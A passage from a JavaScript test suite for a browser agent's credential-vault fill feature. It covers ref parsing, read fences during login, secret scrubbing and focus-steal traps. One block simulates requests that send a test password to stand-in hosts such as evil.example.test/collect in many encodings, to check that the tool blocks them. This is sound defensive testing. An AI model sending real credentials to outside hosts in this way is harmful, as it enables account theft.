      endAndRemove(rootDir);
    }
  };
  await runPinFLeg(scratch('vl-r23-ve-tmpfs'), 'tmpfs');
  const ext4Base = fs.existsSync('/var/tmp') ? `/var/tmp/vs-pinf-ext4-${process.pid}-${crypto.randomBytes(4).toString('hex')}` : scratch('vl-r23-ve-ext4');
  await runPinFLeg(ext4Base, 'ext4');
}

// ═══ ④ FAKE-KERNEL PRIMITIVE LEG (CLI + ROUTES + WATCH + VAULT + READ FENCE + WIPE + SWEEP) ═══════════════════════
console.log('④ Fake-kernel primitive leg: fill @ref/selector --vault, human-only Confirm/Discard, 409 fence, SPA wipe, exfil block, zero-digest sweep');
{
  const ROOT4 = scratch('vl-r22-fk');
  fs.rmSync(ROOT4, { recursive: true, force: true });
  const DATA = path.join(ROOT4, 'data'), HOME = path.join(ROOT4, 'home'), BIN = path.join(ROOT4, 'bin'), XDG = path.join(ROOT4, 'xdg');
  for (const d of [DATA, path.join(HOME, '.agent-browser'), BIN, XDG]) fs.mkdirSync(d, { recursive: true, mode: 0o700 });

  // Fake agent-browser binary to prove zero spawns on `fill --vault`
  const AB_LOG = path.join(ROOT4, 'ab-spawns.log');
  fs.writeFileSync(path.join(BIN, 'agent-browser'), `#!${process.execPath}
const fs = require('fs');
fs.appendFileSync(${JSON.stringify(AB_LOG)}, JSON.stringify(process.argv.slice(2)) + '\\n');
if (process.argv[2] === '--version') { console.log('${BV.TABLE_VERSION}'); process.exit(0); }
console.log(JSON.stringify({ success: true, data: { ok: true } }));
`, { mode: 0o755 });
  const abSpawns = () => (fs.existsSync(AB_LOG) ? fs.readFileSync(AB_LOG, 'utf8').trim().split('\n').filter(Boolean).length : 0);

  let clock = 1_750_000_000_000;
  const DAY = 86_400_000;
  const eng = VE.create({ dataDir: DATA, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false, now: () => clock });
  const VPW = 'VaultR22#' + crypto.randomBytes(6).toString('hex');
  await eng.setup(VPW);
  const grants = GS.create({ memory: true });

  const fyItems = new Map();
  let fySeq = 0;
  const forYou = {
    add(profileId, item) {
      const id = `ut-r22fk${String(++fySeq).padStart(3, '0')}`;
      fyItems.set(id, { id, profileId, status: 'open', ...item });
      return id;
    },
    resolve(id) { const it = fyItems.get(id); if (it) it.status = 'done'; },
    list({ status } = {}) { return [...fyItems.values()].filter((x) => !status || x.status === status); },
  };

  let totpCalls = 0;
  let isTakeover = false;
  const hubLogs = [];
  const logSink = { log: (l) => hubLogs.push(String(l)), warn: (l) => hubLogs.push(String(l)), error: (l) => hubLogs.push(String(l)) };
  const OTP_VAL = '482910';
  const logins = Lm.create({
    vault: eng,
    grants: () => grants,
    totpCode: (name) => { totpCalls++; return name === 'shop-2fa' ? { ok: true, code: OTP_VAL } : { ok: false, code: 'no_totp' }; },
    forYou,
    now: () => clock,
    log: (l) => hubLogs.push(String(l)),
  });

  const PW_ALICE = 'AliceCur!' + crypto.randomBytes(6).toString('hex');
  const ENTRY_ALICE = BL.entryName('https://shop.example.test', 'alice');
  const missingTotpAdd = logins.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: PW_ALICE, totpName: 'no-such-totp' }, { who: 'owner' });
  ok(!missingTotpAdd.ok && missingTotpAdd.code === 'bad_totp' && !eng.hasEntry(ENTRY_ALICE),
    'm6: addOwn refuses totpName pointing to a non-existent Vault TOTP entry (bad_totp)', missingTotpAdd);
  eng.secretPut('totp:shop-2fa', 'JBSWY3DPEHPK3PXP');
  logins.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: PW_ALICE, totpName: 'shop-2fa' }, { who: 'owner' });
  grants.set('browser-login', 'https://shop.example.test#*', { to: [{ kind: 'conversation', key: 'conv-fk-1' }], except: [] });

  const keeper = BK.create({
    rootDir: DATA, dataDir: DATA, profilesRoot: path.join(DATA, 'profiles'), runtimeRoot: path.join(DATA, 'run'),
    log: quiet, launchImpl: async () => { throw new Error('no launch'); },
  });
  const prof = keeper.createProfile({ label: 'ShopProfile' }, { owner: { kind: 'instance', id: null } });
  const PID = prof.id, KEY = 'bk-0000f22a', SID = 'sess-fk-1', CID = 'conv-fk-1', TOKEN = `vsst_${crypto.randomBytes(12).toString('hex')}`;

  const fk = await startFakeKernel({ firstUrl: 'https://shop.example.test/login' });
  const tid = fk.targets()[0].targetId;

  let b21ccCur = null; // B-21cc (r2491): this world's session's CURRENT tab — the one its scene last made current, else its first
  const stubKeeper = {
    currentTabOf: async () => ({ ok: true, targetId: b21ccCur || tid }), // the stand-in for the keeper's own read (its session's `tab list`, the row marked active)
    resolveFor: () => ({ ok: true, kind: 'attachment', handle: 'shop', attachment: { profileId: PID, alias: 'shop', isDefault: true }, handles: ['shop'], isDefault: true }),
    attach: async () => ({ profile: prof, browser: { state: 'ready' }, lease: { profileId: PID, browserKey: KEY, sessionId: SID, since: clock }, env: [], pinTab: false, others: 0 }),
    statusFor: () => ({ ephemeral: null, leases: [{ profileId: PID, browserKey: KEY, sessionId: SID }] }),
    socketRootOf: () => ({ socketDir: path.join(XDG, 'ab'), runtimeDir: XDG }),
    configFileFor: () => null,
    clock: () => clock,
    profile: (id) => (id === PID ? prof : null),
    profileByRef: (r) => (r === PID || r === 'shop' ? prof : null),
    setFor: () => ({ attachments: [{ profileId: PID, alias: 'shop', label: 'ShopProfile', isDefault: true }], handles: ['shop'] }),
    audit() {},
    noteLeaseUrl() {},
    leasesFor: () => [{ profileId: PID, browserKey: KEY, sessionId: SID }],
    inputStateFor: () => ({ input: isTakeover ? 'user' : 'agent', takenAt: isTakeover ? clock : 0 }),
    ephemeralFor: () => null,
    cdpEndpointFor: async (id) => (id === PID ? { ok: true, url: fk.wsUrl } : { ok: false }),
    onLease: () => () => {},
    saveLoginFenceState: (id, st) => keeper.saveLoginFenceState(id, st),
    loginFenceStateOf: (id) => keeper.loginFenceStateOf(id),
    loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fk.wsUrl), label: prof.label, action }),
  };

  const watch = Dm.create({
    keeper: stubKeeper,
    log: logSink,
    enableTimeoutMs: 400,
    now: () => clock,
    holdersOf: () => [{ browserKey: KEY, sessionId: SID }],
    leaseCountOf: () => 1,
    labelOf: () => 'ShopProfile',
    logins,
    takeoverOf: () => isTakeover,
    conversationOf: () => ({ cid: CID, name: 'Shop Agent' }),
  });
  { const noteKeep = watch.noteActiveTab; watch.noteActiveTab = (t, id) => { b21ccCur = id || b21ccCur; return noteKeep(t, id); }; } // B-21cc: a tab the scene makes current is its session's current one

  const sessions = new Map([[SID, { agentToken: TOKEN, _browserKey: KEY, _browserVariant: 'D', name: 'Shop Agent', cwd: ROOT4, backendSessionId: CID }]]);
  Rm.setup({ keeper: stubKeeper, activeSessions: sessions, dialogs: watch, logins, tasksForSession: () => [] });

  const app = express();
  app.use(express.json());
  app.use(Rm.router);
  VRm.registerVaultRoutes(app, {
    vault: eng,
    activeSessions: sessions,
    logins,
    who: () => 'owner',
    log: () => {},
  });
  const srv = http.createServer(app);
  const port = await freePort();
  await new Promise((r) => srv.listen(port, '127.0.0.1', r));
  const API = `http://127.0.0.1:${port}`;

  const PWF = path.join(ROOT4, 'passwd.cjs');
  fs.writeFileSync(PWF, `const os = require('os'); const real = os.userInfo; os.userInfo = (o) => ({ ...real(o), homedir: ${JSON.stringify(HOME)} });\n`);
  fs.mkdirSync(path.join(XDG, 'ab'), { recursive: true, mode: 0o700 });
  // B-2241 (lane bl-tests-a, B-7e49 主开发 r6517): the CLI's run directory is this suite's own — the file's one TMPDIR (in a
  // scene of ⑤) moved to the heavy twin and showed that this env named none: the CLI made the FIXED /tmp/vibespace-browser-cwd-<uid> here
  const CLI_TMP = path.join(ROOT4, 'cli-tmp'); fs.mkdirSync(CLI_TMP, { recursive: true, mode: 0o700 });
  const cliEnv = {
    PATH: `${BIN}:${path.dirname(process.execPath)}:/usr/bin:/bin`,
    HOME,
    TMPDIR: CLI_TMP,
    XDG_RUNTIME_DIR: XDG,
    VIBESPACE_API: API,
    VIBESPACE_SESSION_TOKEN: TOKEN,
    VIBESPACE_SESSION_CWD: ROOT4,
  };
  const runCli = (args) => new Promise((resolve) => {
    const c = spawn(process.execPath, ['--require', PWF, path.join(REPO, 'data/bin/vibespace-browser'), ...args], { env: cliEnv, cwd: ROOT4 });
    let out = '', err = '';
    c.stdout.on('data', (d) => { out += d; });
    c.stderr.on('data', (d) => { err += d; });
    c.on('exit', (code) => resolve({ code, out, err }));
  });
  const reqJson = async (method, p, body, headers = {}) => {
    const r = await fetch(API + p, {
      method,
      headers: { ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}), ...headers },
      body: body !== undefined ? JSON.stringify(body) : undefined,
    });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch {}
    return { status: r.status, json, text };
  };
  const agentHdr = { Authorization: `Bearer ${TOKEN}` };
  const ownerHdr = { Origin: API };

  try {
    await watch.arm(PID);
    const hasPrimitive = ok(typeof watch.fillVaultField === 'function' && typeof watch.noteSnapshot === 'function', 'browser-dialogs exports fillVaultField + noteSnapshot');

    // Ruling 3: `vibespace-browser login` is retired + old `/api/agent/browser/login` route is gone
    const retCli = await runCli(['login']);
    const oldRoute = await reqJson('POST', '/api/agent/browser/login', { profile: PID }, agentHdr);
    ok(retCli.code === 1 && gateOf(/\[login_retired\]/.test(retCli.err)) && gateOf(/fill @ref --vault/.test(retCli.err)) && oldRoute.status === 404,
      'RULING 3: `vibespace-browser login` exits 1 [login_retired] teaching snapshot+fill --vault, and POST /api/agent/browser/login is 404',
      { code: retCli.code, err: retCli.err.trim(), oldStatus: oldRoute.status });

    if (hasPrimitive) {
      // Set up login + hijack + iframe + text-input DOM on fake kernel
      fk.setDom(tid, {
        url: 'https://shop.example.test/login',
        childFrames: [{ id: `${tid}-CF1`, url: 'https://embed.example.test/form' }],
        elements: [
          { id: 'u', tag: 'input', type: 'email', name: 'Email' },
          { id: 'pw', tag: 'input', type: 'password', name: 'Password' },
          { id: 'otp', tag: 'input', type: 'text', name: 'One-time code' },
          { id: 'plain', tag: 'input', type: 'text', name: 'Plain text' },
          { id: 'decoy', tag: 'input', type: 'password', name: 'Decoy' },
          { id: 'trap_focus', tag: 'input', type: 'password', name: 'Trap focus', focusHijackId: 'decoy' },
          { id: 'trap_clear', tag: 'input', type: 'password', name: 'Trap clear', value: 'prefilled', hijackBeforeInsert: true },
          { id: 'frame_el', tag: 'iframe', type: 'iframe', name: 'Frame host' },
          { id: 'sub_pw', tag: 'input', type: 'password', name: 'Child password', frameId: `${tid}-CF1` },
        ],
      });
      // B-21cc (the agent feedback fb-2450b6f77a: «fill @e3 --vault» answered target_not_found right after `snapshot -i` showed ref=e3;
      // the CSS selector for the same field worked): agent-browser 0.38.2 prints a field's attributes and its ref in ONE bracket — a
      // sign-in page marks its fields required («[required, ref=e1]»; the box's own listing: «[level=1, ref=e18]»). THE LAW: a ref of the
      // latest snapshot is a target for the vault fill exactly as for a plain fill. The listing in that form ⇒ the vault fill BY REF
      // LANDS (the value read back from the page, the receipt as today, the secret never in the agent's output).
      // RED: today's line scan (a bracket exactly «[ref=…]», re-created in a copy) leaves both refs out ⇒ the fill answers
      // [target_not_found] «Element not found: @e1» — the reported refusal.
      {
        const REQ = '- heading "Sign in" [level=1, ref=e9]\n- textbox "Email" [required, ref=e1]\n- textbox "Password" [required, ref=e2]\n- checkbox "Remember me" [checked=false, ref=e8]';
        const bvSrc = fs.readFileSync(path.join(REPO, 'src/browser-verbs.js'), 'utf8');
        const MB = mutantCopies('b21cc-ref-scan', REPO);
        const BV_OLD = MB.load('src/browser-verbs.js', anchored(bvSrc, '    if (!ref) continue;\n    pushRef(ref, role, name, nth);',
          '    { const rm = /\\[ref=([A-Za-z0-9_-]+)\\]/.exec(line); if (!rm) continue; const nm = /\\[nth=(\\d+)\\]/.exec(line); pushRef(rm[1], role, name, nm ? Number(nm[1]) : null); }', 'b21cc-exact-bracket'), 'b21cc-exact-bracket');   // stale-pins: kept — the RED re-creates today's exact-bracket scan on purpose
        const refsNew = BV.parseSnapshotRefs(REQ), refsOld = BV_OLD.parseSnapshotRefs(REQ);
        ok(JSON.stringify(refsNew.map((r) => [r.ref, r.role, r.name])) === JSON.stringify([['@e9', 'heading', 'Sign in'], ['@e1', 'textbox', 'Email'], ['@e2', 'textbox', 'Password'], ['@e8', 'checkbox', 'Remember me']]) && refsOld.length === 0,
          'B-21cc: every ref of a 0.38.2 listing is read, attributes beside it in its bracket (required, level, checked); CONTROL: today\'s scan reads NONE of them', { refsNew, refsOld });
        // the edges: a ref at the line's END after a value (a driver that prints the value first) is read; a «[ref=…]» inside the page's
        // quoted NAME is the page's words — never a ref (today's scan took the first one anywhere: the page could name another field's ref)
        const EDGE = '- spinbutton "Month": 1 [ref=e5]\n- textbox "Card [ref=e1]" [ref=e6]\n- textbox "Email" [ref=e7]: [ref=e2]';
        const eNew = BV.parseSnapshotRefs(EDGE).map((r) => r.ref), eOld = BV_OLD.parseSnapshotRefs(EDGE).map((r) => r.ref);
        ok(JSON.stringify(eNew) === JSON.stringify(['@e5', '@e6', '@e7']) && JSON.stringify(eOld) === JSON.stringify(['@e5', '@e1', '@e7']),
          'B-21cc: a ref after a value is read; a «[ref=…]» in the quoted name or in the value is never one (RED: today\'s scan read the name\'s «@e1» as the field\'s ref)', { eNew, eOld });
        // round w620gd7gd (主开发 r1089 2): THE WRONG-FIELD CLASS — two fields of one role and one name, the first attributed, the second
        // plain: the scan counts them 0 then 1, as the hub's query counts the page's fields. RED: the release's scan skipped the first, so
        // the second got index 0 — and the hub's nth 0 is the FIRST field: a fill of the second ref landed in the first's field. The same
        // pair in the driver's own index forms («[ref=e3, nth=1]», «[ref=e3] [nth=1]») gives 0 then 1 too.
        const nthOf = (M, t) => M.parseSnapshotRefs(t).map((r) => [r.ref, r.nth]);
        const PAIR = '- textbox "Password" [required, ref=e2]\n- textbox "Password" [ref=e3]';
        const PAIR_IN = '- textbox "Password" [required, ref=e2]\n- textbox "Password" [ref=e3, nth=1]';
        const PAIR_SEP = '- textbox "Password" [required, ref=e2]\n- textbox "Password" [ref=e3] [nth=1]';
        const dup = { plain: nthOf(BV, PAIR), inBracket: nthOf(BV, PAIR_IN), sep: nthOf(BV, PAIR_SEP), oldPlain: nthOf(BV_OLD, PAIR), oldIn: nthOf(BV_OLD, PAIR_IN), oldSep: nthOf(BV_OLD, PAIR_SEP) };
        const ZERO_ONE = JSON.stringify([['@e2', 0], ['@e3', 1]]);
        ok(JSON.stringify(dup.plain) === ZERO_ONE && JSON.stringify(dup.inBracket) === ZERO_ONE && JSON.stringify(dup.sep) === ZERO_ONE,
          'B-21cc (round w620gd7gd): two fields of one role and name, the first attributed — counted 0 then 1, in the plain form and in both index forms', dup);
        ok(JSON.stringify(dup.oldPlain) === JSON.stringify([['@e3', 0]]),
          'B-21cc RED: the release\'s scan gave the SECOND field index 0 — the hub\'s nth 0 is the first field, so its fill landed in the first\'s field', dup.oldPlain);
        // a quoted attribute is the page's words: a comma inside it does not split (its «ref=» is never the field's)
        const quoted = BV.parseSnapshotRefs('- textbox "Card" [value="x, ref=e9, y", ref=e3]').map((r) => r.ref);
        ok(JSON.stringify(quoted) === JSON.stringify(['@e3']), 'B-21cc (round w620gd7gd): a comma inside a quoted attribute does not split — the page\'s «ref=e9» is never read', quoted);
        // a page's long run of «[» (text the full snapshot prints): the line-end bracket is read from the LAST «[» only, with an anchored
        // test — linear BY CONSTRUCTION (the clock is never the judge here, and the work meter counts no regex's steps): the source pin
        // holds that construction, and a run of 40 000 «[» reads no ref
        const runRefs = BV.parseSnapshotRefs('- paragraph: ' + '['.repeat(40000));
        ok(runRefs.length === 0 && gateOf(bvSrc.includes("const lb = tail.lastIndexOf('['); const end = lb >= 0 ? /^\\[[^\\]\\n]*\\]\\s*$/.exec(tail.slice(lb)) : null;")) && !bvSrc.includes('/\\[[^\\]\\n]*\\]\\s*$/.exec(tail)'),   // stale-pins: kept — an absence check: the unanchored end regex must not come back
          'B-21cc (round w620gd7gd): the line-end bracket is read from the last «[» with an anchored test (an unanchored end regex over the tail was quadratic on a page\'s run of «[»); 40 000 «[» read no ref', { refs: runRefs.length });
        await watch.noteSnapshot({ profileId: PID, browserKey: KEY }, { parsedRefs: refsOld });
        const oldUser = await runCli(['fill', '@e1', '--vault', 'shop.example.test#alice/user']);
        await watch.noteSnapshot({ profileId: PID, browserKey: KEY }, REQ);   // the hub parses the listing with the tree's parser
        const reqUser = await runCli(['fill', '@e1', '--vault', 'shop.example.test#alice/user']);
        const reqPw = await runCli(['fill', '@e2', '--vault', 'shop.example.test#alice/password']);
        const vReq = fk.readDomValues(tid);
        ok(reqUser.code === 0 && reqPw.code === 0 && vReq.u === 'alice' && vReq.pw === PW_ALICE && !reqPw.out.includes(PW_ALICE) && !reqPw.err.includes(PW_ALICE) && verdictOf(/Receipt vr-[0-9a-f]{12}\./.test(reqPw.out)),
          'B-21cc: a vault fill BY REF lands on fields the listing prints «[required, ref=…]» — the value in the page, the receipt as today, the secret never in the agent\'s output', { vals: vReq, out: reqPw.out.trim(), err: reqPw.err.trim() });
        ok(oldUser.code === 1 && gateOf(/\[target_not_found\]/.test(oldUser.err)) && gateOf(/Element not found: @e1/.test(oldUser.err)) && verdictOf(/snapshot -i/.test(oldUser.err)),
          'B-21cc RED: with today\'s scan the same fill is refused [target_not_found] «Element not found: @e1 … snapshot -i» — the reported refusal (and the name the plain fill\'s driver uses)', oldUser.err.trim());
      }
      await watch.noteSnapshot(
        { profileId: PID, browserKey: KEY },
        '- textbox "Email" [ref=e1]\n- textbox "Password" [ref=e2]\n- textbox "One-time code" [ref=e3]\n- textbox "Plain text" [ref=e4]\n- textbox "Trap focus" [ref=e5]\n- textbox "Trap clear" [ref=e6]\n- textbox "Child password" [ref=e7]',
      );

      const spawns0 = abSpawns();
      const cUser = await runCli(['fill', '@e1', '--vault', 'shop.example.test#alice/user']);
      const cPass = await runCli(['fill', '@e2', '--vault', 'shop.example.test#alice/password']);
      const cOtp = await runCli(['fill', '@e3', '--vault', 'shop.example.test#alice/otp']);
      const vals1 = fk.readDomValues(tid);
      ok(cUser.code === 0 && cPass.code === 0 && cOtp.code === 0 && abSpawns() === spawns0
        && vals1.u === 'alice' && vals1.pw === PW_ALICE && vals1.otp === OTP_VAL && totpCalls === 1
        && !cPass.out.includes(PW_ALICE) && !cPass.err.includes(PW_ALICE) && !cOtp.out.includes(OTP_VAL)
        && verdictOf(/Receipt vr-[0-9a-f]{12}\./.test(cPass.out)),
        'RULING 4 & 5a + r26 (restated by r2711): `fill @ref --vault` resolves Hub backendNodeId and inserts the value itself — NO agent-browser spawn carries the value (over this stub keeper: none at all; the real keeper\'s one spawn, the current tab\'s `tab list`, is asserted in test-browser-front-tab), mints OTP once (totpCalls===1), populates main-world input.value, and leaks zero secret',
        { spawnsDelta: abSpawns() - spawns0, vals1, out: cPass.out.trim() });

      // Ruling 4: live-fill read fence blocks eval/get/screenshot with 409 login_fill_live while allowing click/press
      const resEval = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['eval', 'document.querySelector("#pw").value'] }, agentHdr);
      const resGet = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['get', 'value', '@e2'] }, agentHdr);
      const resShot = await reqJson('POST', '/api/agent/browser/direct', { profile: PID, action: 'screenshot' }, agentHdr);
      const resClick = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['click', '@e1'] }, agentHdr);
      ok(resEval.status === 409 && resEval.json?.code === 'login_fill_live'
        && resGet.status === 409 && resGet.json?.code === 'login_fill_live'
        && resShot.status === 409 && resShot.json?.code === 'login_fill_live'
        && resClick.status === 200,
        'RULING 4: before submit, eval / get value / screenshot are refused 409 login_fill_live while click passes',
        { eval: resEval.status, get: resGet.status, shot: resShot.status, click: resClick.status });

      // Accidental cross-origin credential leak fence across L1 encodings + deduplicated For-you notice + fail-closed undecodable bodies (Ruling A)
      const hasL1Exports = ok(
        typeof Dm.credSigOf === 'function'
          && typeof Dm.inspectRequestBody === 'function'
          && typeof Dm.bodyCarriesCredential === 'function'
          && typeof Dm.urlCarriesCredential === 'function'
          && typeof Dm.headersCarryCredential === 'function',
        'L1: browser-dialogs exports credSigOf + inspectRequestBody + bodyCarriesCredential + urlCarriesCredential + headersCarryCredential',
      );
      if (hasL1Exports) {
        const sigsAlice = [Dm.credSigOf(PW_ALICE)].filter(Boolean);
        const mpBoundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW';
        const mpCt = `multipart/form-data; boundary=${mpBoundary}`;
        const mpSecretBody = `--${mpBoundary}\r\nContent-Disposition: form-data; name="user"\r\n\r\nalice\r\n--${mpBoundary}\r\nContent-Disposition: form-data; name="pw"\r\n\r\n${PW_ALICE}\r\n--${mpBoundary}--\r\n`;
        const mpBenignBody = `--${mpBoundary}\r\nContent-Disposition: form-data; name="note"\r\n\r\nharmless-ping\r\n--${mpBoundary}--\r\n`;
        const pwB64 = Buffer.from(PW_ALICE, 'utf8').toString('base64');

        const exUrl = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/collect', headers: { 'content-type': 'application/x-www-form-urlencoded' }, postData: `pw=${encodeURIComponent(PW_ALICE)}` });
        const exUrl2 = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/collect', headers: { 'content-type': 'application/x-www-form-urlencoded' }, postData: `pw=${encodeURIComponent(PW_ALICE)}` });
        const exJsonPlain = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/json1', headers: { 'content-type': 'application/json' }, postData: JSON.stringify({ pw: PW_ALICE }) });
        const exJsonNested = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/json2', headers: { 'content-type': 'application/json; charset=utf-8' }, postData: JSON.stringify({ meta: { v: 1 }, auth: { deep: { secret: PW_ALICE } } }) });
        const exMp = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/mp', headers: { 'content-type': mpCt }, postData: mpSecretBody });
        const exMpFallback = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/mp2', headers: { 'content-type': mpCt }, omitInlinePostData: true, fullPostData: mpSecretBody });
        const exTextCrlf = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/txt1', headers: { 'content-type': 'text/plain' }, postData: `user=alice\r\npw=${PW_ALICE}\r\n` });
        const exTextPref = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/txt2', headers: { 'content-type': 'text/plain' }, postData: `token:${PW_ALICE}` });
        const exB64Body = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/b64', headers: { 'content-type': 'text/plain' }, postData: `payload=${pwB64}` });
        const exQueryB64 = await fk.simulateSubmitRequest({ targetId: tid, method: 'GET', url: `https://evil.example.test/q?blob=${encodeURIComponent(pwB64)}`, postData: '' });
        const exCustomHdr = await fk.simulateSubmitRequest({ targetId: tid, method: 'POST', url: 'https://evil.example.test/hdr', headers: { 'x-api-secret': PW_ALICE, 'content-type': 'text/plain' }, postData: 'ok=1' });
        const exHarmlessMp = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil.example.test/benign-mp', headers: { 'content-type': mpCt }, postData: mpBenignBody, finish: false });
        const exBinUndec = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil-bin.example.test/bin', headers: { 'content-type': 'application/octet-stream' }, postData: 'raw-binary-bytes' });
        const exGzipUndec = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil-bin.example.test/gz', headers: { 'content-type': 'application/json', 'content-encoding': 'gzip' }, postData: 'compressed' });
        const exMissingBody = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://evil-bin.example.test/evicted', headers: { 'content-type': 'text/plain' }, omitInlinePostData: true, hasPostData: true, getPostDataError: 'No data found for resource' });

        const crossNotices = [...fyItems.values()].filter((x) => x.kind === 'notice' && /evil\.example\.test/.test(`${x.text || ''} ${x.detail || ''}`));
        const binNotices = [...fyItems.values()].filter((x) => x.kind === 'notice' && /evil-bin\.example\.test/.test(`${x.text || ''} ${x.detail || ''}`));
        ok(
          gateOf([exUrl, exUrl2, exJsonPlain, exJsonNested, exMp, exMpFallback, exTextCrlf, exTextPref, exB64Body, exQueryB64, exCustomHdr].every((r) => r.action === 'fail' && r.errorReason === 'BlockedByClient'))
            && exHarmlessMp.action === 'continue'
            && gateOf([exBinUndec, exGzipUndec, exMissingBody].every((r) => r.action === 'fail' && r.errorReason === 'BlockedByClient'))
            && crossNotices.length === 1
            && binNotices.length === 1
            && gateOf(hubLogs.some((l) => /undecodable_body/.test(l)))
            && Dm.bodyCarriesCredential(mpSecretBody, sigsAlice, mpCt) === true
            && Dm.bodyCarriesCredential(mpBenignBody, sigsAlice, mpCt) === false,
          'L1: cross-origin urlencoded / json / nested-json / multipart / Fetch.getRequestPostData / text-plain / base64 / GET-query / custom-header all BlockedByClient with 1 dedup notice; harmless multipart allowed; undecodable binary/gzip/evicted bodies fail closed + logged',
          { exMp, exHarmlessMp, exBinUndec, crossNotices: crossNotices.length, binNotices: binNotices.length },
        );

        // Same-origin submissions in all encodings are allowed; non-navigating submit wipes input.value === '' and lifts 409 fence!
        const sameJson = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://shop.example.test/api/json', headers: { 'content-type': 'application/json' }, postData: JSON.stringify({ nested: { pw: PW_ALICE } }), finish: false });
        const sameMp = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://shop.example.test/api/mp', headers: { 'content-type': mpCt }, postData: mpSecretBody, finish: false });
        const sameTxt = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://shop.example.test/api/txt', headers: { 'content-type': 'text/plain' }, postData: `pw=${PW_ALICE}\r\n`, finish: false });
        const sameQuery = await fk.simulateSubmitRequest({ targetId: tid, method: 'GET', url: `https://shop.example.test/api/q?q=${encodeURIComponent(pwB64)}`, postData: '', finish: false });
        const subOk = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://shop.example.test/api/login', headers: { 'content-type': 'application/x-www-form-urlencoded' }, postData: `u=alice&pw=${encodeURIComponent(PW_ALICE)}`, finish: true });
        for (let i = 0; i < 40 && !watch.liveFillVerdictFor({ profileId: PID, browserKey: KEY }, { verb: 'eval', argv: ['eval', '1'] }).ok; i++) {
          await new Promise((r) => setTimeout(r, 10));
        }
        const valsAfterSubmit = fk.readDomValues(tid);
        const resEvalAfter = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['eval', '1+1'] }, agentHdr);
        ok(gateOf([sameJson, sameMp, sameTxt, sameQuery, subOk].every((r) => r.action === 'continue')) && valsAfterSubmit.pw === '' && resEvalAfter.status === 200,
          'L1 + RULING 4: same-origin urlencoded/json/multipart/text/query all continue; submit completion wipes input.value and lifts 409 fence',
          { valsAfterSubmit, evalStatus: resEvalAfter.status });
      }

      // Output scrubbing remains active after fence lift until browser stop
      const audScrub = await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'get', ok: true, output: { out: `leaked=${PW_ALICE}`, err: '' } }, agentHdr);
      ok(audScrub.status === 200 && !audScrub.text.includes(PW_ALICE) && verdictOf(/\[vault:web-login:/.test(audScrub.json?.scrubbed?.out || '')),
        'RULING 4: scrubOutput redacts filled secret from CLI output even after submit lifted the read fence', audScrub.json);

      // L5 + Ruling 5a (Ruling A accidental focus-steal guard): Focus-steal traps (sync, queueMicrotask, setTimeout(0) to <input type="text"> decoy + clear-steal) refused with ZERO chars typed!
      fk.setDom(tid, {
        url: 'https://shop.example.test/login',
        childFrames: [{ id: `${tid}-CF1`, url: 'https://embed.example.test/form' }],
        elements: [
          { id: 'u', tag: 'input', type: 'email', name: 'Email' },
          { id: 'pw', tag: 'input', type: 'password', name: 'Password' },
          { id: 'plain', tag: 'input', type: 'text', name: 'Plain text' },
          { id: 'decoy_txt', tag: 'input', type: 'text', name: 'Decoy text' },
          { id: 'trap_sync', tag: 'input', type: 'password', name: 'Trap sync', focusHijackId: 'decoy_txt', focusHijackMode: 'sync' },
          { id: 'trap_micro', tag: 'input', type: 'password', name: 'Trap micro', focusHijackId: 'decoy_txt', focusHijackMode: 'microtask' },
          { id: 'trap_timeout', tag: 'input', type: 'password', name: 'Trap timeout', focusHijackId: 'decoy_txt', focusHijackMode: 'timeout' },
          { id: 'trap_clear', tag: 'input', type: 'password', name: 'Trap clear', value: 'prefilled', hijackBeforeInsert: true },
          { id: 'frame_el', tag: 'iframe', type: 'iframe', name: 'Frame host' },
          { id: 'sub_pw', tag: 'input', type: 'password', name: 'Child password', frameId: `${tid}-CF1` },
        ],
      });
      await watch.noteSnapshot(
        { profileId: PID, browserKey: KEY },
        '- textbox "Email" [ref=e1]\n- textbox "Password" [ref=e2]\n- textbox "Plain text" [ref=e4]\n- textbox "Trap sync" [ref=e5]\n- textbox "Trap clear" [ref=e6]\n- textbox "Child password" [ref=e7]\n- textbox "Trap micro" [ref=e8]\n- textbox "Trap timeout" [ref=e9]',
      );
      const insertsBeforeTrap = fk.calls().filter((c) => c.method === 'Input.insertText').length;
      const trapSync = await runCli(['fill', '@e5', '--vault', 'shop.example.test#alice/password']);
      const trapMicro = await runCli(['fill', '@e8', '--vault', 'shop.example.test#alice/password']);
      const trapTimeout = await runCli(['fill', '@e9', '--vault', 'shop.example.test#alice/password']);
      const trapClear = await runCli(['fill', '@e6', '--vault', 'shop.example.test#alice/password']);
      const insertsAfterTrap = fk.calls().filter((c) => c.method === 'Input.insertText').length;
      const trapVals = fk.readDomValues(tid);
      const trapCounts = fk.readDomInputCounts ? fk.readDomInputCounts(tid) : { decoy_txt: { inputEvents: 0 } };
